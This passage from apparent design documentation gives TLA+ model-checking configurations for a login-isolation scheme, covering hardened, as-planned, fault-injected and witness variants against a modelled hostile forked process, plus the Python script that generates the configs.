W_HostileFoundNothing == ~(forked /\ Hostile /\ stolen = {Own} /\ Done)
=============================================================================
```

### Login configs: the hardened design

`LH_Sub.cfg`

```
\* SiloLoginIsolation: hardened, Silo holds no login
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
  NoLeak
  ForkCannotRevokeMain
  MainNeverSignedOut
PROPERTIES
  MainEndsSignedIn
```

`LH_Vault.cfg`

```
\* SiloLoginIsolation: hardened, the boundary holds the login
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy", "Vault"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
  NoLeak
  ForkCannotRevokeMain
  MainNeverSignedOut
PROPERTIES
  MainEndsSignedIn
```

`LH_Sub_Wide.cfg`

```
\* SiloLoginIsolation: hardened (Sub), wider bounds
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy"}
  Hostile = TRUE
  MaxExpire = 5
  MaxSignIns = 3
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
  NoLeak
  ForkCannotRevokeMain
  MainNeverSignedOut
PROPERTIES
  MainEndsSignedIn
```

`LH_Vault_Wide.cfg`

```
\* SiloLoginIsolation: hardened (Vault), wider bounds
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy", "Vault"}
  Hostile = TRUE
  MaxExpire = 5
  MaxSignIns = 3
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
  NoLeak
  ForkCannotRevokeMain
  MainNeverSignedOut
PROPERTIES
  MainEndsSignedIn
```

### Login configs: the plan as written

`LN1-ForkDiskClean.cfg`

```
\* SiloLoginIsolation: plan as written (N1), ForkDiskClean
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
```

`LN1-NoLeak.cfg`

```
\* SiloLoginIsolation: plan as written (N1), NoLeak
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  NoLeak
```

`LN1-ForkCannotRevokeMain.cfg`

```
\* SiloLoginIsolation: plan as written (N1), ForkCannotRevokeMain
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkCannotRevokeMain
```

`LN1-MainNeverSignedOut.cfg`

```
\* SiloLoginIsolation: plan as written (N1), MainNeverSignedOut
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  MainNeverSignedOut
```

`LN2-ForkDiskClean.cfg`

```
\* SiloLoginIsolation: plan as written (N2), ForkDiskClean
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "ZeroFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
```

`LN2-NoLeak.cfg`

```
\* SiloLoginIsolation: plan as written (N2), NoLeak
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "ZeroFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  NoLeak
```

`LN2-ForkCannotRevokeMain.cfg`

```
\* SiloLoginIsolation: plan as written (N2), ForkCannotRevokeMain
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "ZeroFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkCannotRevokeMain
```

`LN2-MainNeverSignedOut.cfg`

```
\* SiloLoginIsolation: plan as written (N2), MainNeverSignedOut
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "ZeroFile"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  MainNeverSignedOut
```

`LN_carry.cfg`

```
\* SiloLoginIsolation: plan as written, no hostile process: a fork you let carry the login
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore"}
  Hostile = FALSE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  MainNeverSignedOut
```

### Login configs: requirements off, planted faults and witnesses

Each is `LH_Sub.cfg` changed as the table says. One of each kind is printed in full.

| Config | Rules | Other constants | Checks |
|---|---|---|---|
| `LA_Sub_KeepLoginOnRestore` | without `KeepLoginOnRestore` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Sub_NoCarryCopy` | without `NoCarryCopy` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Sub_PunchFree` | without `PunchFree` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Sub_RemoveFile` | without `RemoveFile` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Sub_ScrubCopies` | without `ScrubCopies` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Vault_KeepLoginOnRestore` | without `KeepLoginOnRestore`, with `Vault` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Vault_NoCarryCopy` | without `NoCarryCopy`, with `Vault` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Vault_PunchFree` | without `PunchFree`, with `Vault` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Vault_RemoveFile` | without `RemoveFile`, with `Vault` | as hardened | every invariant, `MainEndsSignedIn` |
| `LA_Vault_ScrubCopies` | without `ScrubCopies`, with `Vault` | as hardened | every invariant, `MainEndsSignedIn` |
| `LM_Sub` | all | `Mutant = "provider_down"` | `MainEndsSignedIn` |
| `LM_Vault` | with `Vault` | `Mutant = "provider_down"` | `MainEndsSignedIn` |
| `LW_Sub_W_CarryRefused` | all | as hardened | `W_CarryRefused` |
| `LW_Sub_W_ForkOwn` | all | as hardened | `W_ForkOwn` |
| `LW_Sub_W_ForkSharesVault` | all | as hardened | `W_ForkSharesVault` |
| `LW_Sub_W_HostileFoundNothing` | all | as hardened | `W_HostileFoundNothing` |
| `LW_Sub_W_RestoreKept` | all | as hardened | `W_RestoreKept` |
| `LW_Sub_W_Rotated` | all | as hardened | `W_Rotated` |
| `LW_Vault_W_CarryRefused` | with `Vault` | as hardened | `W_CarryRefused` |
| `LW_Vault_W_ForkOwn` | with `Vault` | as hardened | `W_ForkOwn` |
| `LW_Vault_W_ForkSharesVault` | with `Vault` | as hardened | `W_ForkSharesVault` |
| `LW_Vault_W_HostileFoundNothing` | with `Vault` | as hardened | `W_HostileFoundNothing` |
| `LW_Vault_W_RestoreKept` | with `Vault` | as hardened | `W_RestoreKept` |
| `LW_Vault_W_Rotated` | with `Vault` | as hardened | `W_Rotated` |

`LA_Sub_PunchFree.cfg`

```
\* SiloLoginIsolation: hardened (Sub) without PunchFree
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  TypeOK
  ForkDiskClean
  NoLeak
  ForkCannotRevokeMain
  MainNeverSignedOut
PROPERTIES
  MainEndsSignedIn
```

`LM_Sub.cfg`

```
\* SiloLoginIsolation: hardened (Sub), provider refuses every renewal
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "provider_down"
INVARIANTS
  TypeOK
PROPERTIES
  MainEndsSignedIn
```

`LW_Sub_W_RestoreKept.cfg`

```
\* SiloLoginIsolation: witness W_RestoreKept
\* ACTIONS: SignIn Expire Refresh ReadCreds Checkpoint Restore Fork ForkSignIn HostileRead HostileUse Terminating
SPECIFICATION Spec
CONSTANTS
  Rules = {"RemoveFile", "PunchFree", "ScrubCopies", "KeepLoginOnRestore", "NoCarryCopy"}
  Hostile = TRUE
  MaxExpire = 3
  MaxSignIns = 2
  Mutant = "none"
INVARIANTS
  W_RestoreKept
```

### The generator

Every config above was written by this script, one call per config.

```python
import sys, json
ALL_TD = ["StartReply","ArriveCall","Decide","ReleaseCall","CutReply","Exec","Finish","SendResults","BGetResults","BForward","Retry","ProbeRecv","BRecvAck","Crash","Abandon","SideRequest","HookRemoved","Terminating"]
HARD = ["ArmAck","DisarmAck","ArmSet","WholeReply","Anchored","EndOnRetry","DurableWin","Withhold","RefuseRetry","ServerTruth","Unchanged","CompareFacts","OwnProcessOnly"]
SAFETY = ["TypeOK","DeniedNeverRuns","NoTorn","NoFalseDenial","NoUnjustFailure","SeenAsOwnCallWithError","NextTurnAccepted","NoRegenAfterWithhold","LieFlagged","NoPartialWithhold","NoSilentChange"]
LIVE = ["TurnsEnd","CleanTurnsDone","ProbeEndsDisarmed"]
def q(xs): return "{" + ", ".join('"%s"' % x for x in xs) + "}"
def td(name, title, convs, rules, eager="TRUE", hook="TRUE", hostile="TRUE", reset="FALSE", faults=1, cap=1, mutant="none", inv=SAFETY, props=LIVE):
    out = ["\\* SiloTrafficDenial: " + title, "\\* ACTIONS: " + " ".join(ALL_TD), "SPECIFICATION Spec", "CONSTANTS",
           "  Convs = " + q(convs), "  Eager = " + eager, "  Hook = " + hook, "  Hostile = " + hostile,
           "  RestartReset = " + reset, "  MaxFaults = %d" % faults, "  RetryCap = %d" % cap,
           '  Mutant = "%s"' % mutant, "  Rules = " + q(rules)]
    if inv: out += ["INVARIANTS"] + ["  " + i for i in inv]
    if props: out += ["PROPERTIES"] + ["  " + p for p in props]
    open(name, "w").write("\n".join(out) + "\n")
ALL_LI = ["SignIn","Expire","Refresh","ReadCreds","Checkpoint","Restore","Fork","ForkSignIn","HostileRead","HostileUse","Terminating"]
LHARD = ["RemoveFile","PunchFree","ScrubCopies","KeepLoginOnRestore","NoCarryCopy"]
LSAFE = ["TypeOK","ForkDiskClean","NoLeak","ForkCannotRevokeMain","MainNeverSignedOut"]
def li(name, title, rules, hostile="TRUE", maxexp=3, maxsign=2, mutant="none", inv=LSAFE, props=["MainEndsSignedIn"]):
    out = ["\\* SiloLoginIsolation: " + title, "\\* ACTIONS: " + " ".join(ALL_LI), "SPECIFICATION Spec", "CONSTANTS",
           "  Rules = " + q(rules), "  Hostile = " + hostile, "  MaxExpire = %d" % maxexp,
           "  MaxSignIns = %d" % maxsign, '  Mutant = "%s"' % mutant]
    if inv: out += ["INVARIANTS"] + ["  " + i for i in inv]
    if props: out += ["PROPERTIES"] + ["  " + p for p in props]
    open(name, "w").write("\n".join(out) + "\n")
if __name__ == "__main__":
    exec(sys.argv[1])
```
